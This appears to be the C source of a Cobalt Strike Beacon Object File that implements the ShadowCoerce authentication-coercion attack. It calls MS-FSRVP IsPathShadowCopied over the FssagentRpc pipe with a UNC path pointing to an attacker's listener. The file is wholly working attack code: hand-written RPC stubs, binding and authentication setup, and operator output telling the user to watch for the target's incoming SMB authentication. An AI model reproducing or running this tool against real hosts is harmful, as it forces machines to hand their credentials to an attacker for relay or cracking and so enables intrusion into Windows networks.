/*
 * bof-shadowcoerce <target> <listener>
 *
 * MS-FSRVP coercion: call IsPathShadowCopied (opnum 9) on the target's
 * FssagentRpc interface with a UNC path pointing at the listener.  The File
 * Server Remote VSS agent opens the share, producing an outbound SMB
 * authentication.
 *
 * Requires the File Server VSS Agent Service (FssagentRpc) on the target.
 * RPC authentication is set to PKT_PRIVACY because the FSRVP server expects a
 * protected binding on most builds.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

/* MS-FSRVP: a8e0653c-2744-4389-a61d-7373df8b2292 v1.0 */
static const RPC_SYNTAX_IDENTIFIER fss_ndr32 =
    {{0x8A885D04,0x1CEB,0x11C9,{0x9F,0xE8,0x08,0x00,0x2B,0x10,0x48,0x60}},{2,0}};

/*
 * IsPathShadowCopied([in] handle, [in,string] wchar *ShareName,
 *                    [out] long *ShadowCopyPresent,
 *                    [out] long *ShadowCopyCompatibility,
 *                    [out] long *ErrorCode) -- opnum 9
 *
 * Byte-for-byte the widl output for this interface; the server always returns
 * the three out values, so they must appear in the descriptor even though the
 * coercion only needs the request to be sent.
 */
static const unsigned char fss_proc_fmt[] = {
    0x00, 0x48,
    0x00, 0x00, 0x00, 0x00,
    0x09, 0x00,              /* method 9 */
    0x30, 0x00,              /* stack size = 48 */
    0x32, 0x00,
    0x00, 0x00,
    0x00, 0x00,              /* client buffer = 0 */
    0x20, 0x00,              /* server buffer = 32 */
    0x46, 0x05,              /* 5 params */
    0x0a, 0x01,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x0b, 0x01, 0x08, 0x00, 0x04, 0x00,  /* ShareName */
    0x50, 0x21, 0x10, 0x00, 0x08, 0x00,  /* ShadowCopyPresent */
    0x50, 0x21, 0x18, 0x00, 0x08, 0x00,  /* ShadowCopyCompatibility */
    0x50, 0x21, 0x20, 0x00, 0x08, 0x00,  /* ErrorCode */
    0x70, 0x00, 0x28, 0x00, 0x08, 0x00,  /* return */
    0x00
};

static const unsigned char fss_type_fmt[] = {
    0x00, 0x00,
    0x11, 0x08,              /* FC_RP [simple_pointer] */
    0x25, 0x5c,              /* FC_C_WSTRING */
    0x11, 0x08, 0x08, 0x5c,  /* long * */
    0x11, 0x08, 0x08, 0x5c,  /* long * */
    0x11, 0x08, 0x08, 0x5c,  /* long * */
    0x00
};

static MIDL_STUB_DESC fss_stub;
static RPC_CLIENT_INTERFACE fss_iface;

static void *__RPC_API fss_alloc(size_t n)
{
    return KERNEL32$VirtualAlloc(NULL, n, MEM_COMMIT | MEM_RESERVE,
                                 PAGE_READWRITE);
}

static void __RPC_API fss_free(void *p)
{
    if (p) KERNEL32$VirtualFree(p, 0, MEM_RELEASE);
}

static void fss_init(void)
{
    bof_memzero(&fss_stub, sizeof(fss_stub));
    bof_memzero(&fss_iface, sizeof(fss_iface));

    fss_iface.Length = sizeof(fss_iface);
    fss_iface.InterfaceId.SyntaxGUID.Data1 = 0xa8e0653c;
    fss_iface.InterfaceId.SyntaxGUID.Data2 = 0x2744;
    fss_iface.InterfaceId.SyntaxGUID.Data3 = 0x4389;
    fss_iface.InterfaceId.SyntaxGUID.Data4[0] = 0xa6;
    fss_iface.InterfaceId.SyntaxGUID.Data4[1] = 0x1d;
    fss_iface.InterfaceId.SyntaxGUID.Data4[2] = 0x73;
    fss_iface.InterfaceId.SyntaxGUID.Data4[3] = 0x73;
    fss_iface.InterfaceId.SyntaxGUID.Data4[4] = 0xdf;
    fss_iface.InterfaceId.SyntaxGUID.Data4[5] = 0x8b;
    fss_iface.InterfaceId.SyntaxGUID.Data4[6] = 0x22;
    fss_iface.InterfaceId.SyntaxGUID.Data4[7] = 0x92;
    fss_iface.InterfaceId.SyntaxVersion.MajorVersion = 1;
    fss_iface.InterfaceId.SyntaxVersion.MinorVersion = 0;
    fss_iface.TransferSyntax = fss_ndr32;
    fss_iface.InterpreterInfo = NULL;
    fss_iface.Flags = 0;

    fss_stub.RpcInterfaceInformation = &fss_iface;
    fss_stub.pfnAllocate = fss_alloc;
    fss_stub.pfnFree = fss_free;
    fss_stub.pFormatTypes = fss_type_fmt;
    fss_stub.fCheckBounds = 1;
    fss_stub.Version = 0x50002;
    fss_stub.MIDLVersion = 0x50200ca;
    fss_stub.mFlags = 1;
}

void go(char *args, int alen)
{
    datap parser;
    char *target, *listener;
    int tlen = 0, llen = 0;
    char share[1024];
    wchar_t wshare[1024];
    RPC_CSTR binding = NULL;
    RPC_BINDING_HANDLE bh = NULL;
    RPC_STATUS rs;
    CLIENT_CALL_RETURN ret;
    long st;

    BeaconDataParse(&parser, args, alen);
    target   = BeaconDataExtract(&parser, &tlen);
    listener = BeaconDataExtract(&parser, &llen);
    if (!target || !target[0] || !listener || !listener[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: shadowcoerce <target> <listener>\n");
        return;
    }

    if (listener[0] == '\\' && listener[1] == '\\') {
        bof_strncpy(share, listener, sizeof(share));
    } else {
        bof_strncpy(share, "\\\\", sizeof(share));
        bof_strncat(share, listener, sizeof(share) - bof_strlen(share) - 1);
        bof_strncat(share, "\\share", sizeof(share) - bof_strlen(share) - 1);
    }
    if (bof_a2w(share, wshare, 1024) <= 0) {
        bof_error_text("listener", "share path is too long");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ ShadowCoerce / MS-FSRVP ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target : %s\n", target);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] share  : %s\n", share);

    rs = RPCRT4$RpcStringBindingComposeA(NULL, (RPC_CSTR)"ncacn_np",
            (RPC_CSTR)target, (RPC_CSTR)"\\pipe\\FssagentRpc", NULL, &binding);
    if (rs != RPC_S_OK) {
        bof_error_rpc("RpcStringBindingCompose(ncacn_np)", rs,
                      "cannot build the FSRVP binding");
        return;
    }
    rs = RPCRT4$RpcBindingFromStringBindingA(binding, &bh);
    RPCRT4$RpcStringFreeA(&binding);
    if (rs != RPC_S_OK || !bh) {
        bof_error_rpc("RpcBindingFromStringBinding(FssagentRpc)", rs,
                      "SMB/RPC to the target failed; check port 445 and credentials");
        return;
    }

    rs = RPCRT4$RpcBindingSetAuthInfoA(bh, NULL,
                                       RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                                       RPC_C_AUTHN_WINNT, NULL, 0);
    if (rs != RPC_S_OK)
        bof_error_rpc("RpcBindingSetAuthInfo", rs,
                      "continuing without a protected binding");

    fss_init();
    {
        long present = 0, compat = 0, errcode = 0;

        ret = RPCRT4$NdrClientCall2(&fss_stub, (PFORMAT_STRING)fss_proc_fmt,
                                    bh, (wchar_t *)wshare,
                                    &present, &compat, &errcode);
        st = (long)ret.Simple;

        if (st == 0) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] IsPathShadowCopied returned ERROR_SUCCESS "
                         "(present=%ld compat=%ld errcode=%lu)\n",
                         present, compat, (unsigned long)errcode);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] IsPathShadowCopied returned 0x%08lx\n",
                         (unsigned long)st);
        }
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] watch the listener for an SMB authentication from %s\n",
                 target);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] FSRVP is only present when the File Server VSS Agent "
                 "Service is installed\n");

    RPCRT4$RpcBindingFree(&bh);
}
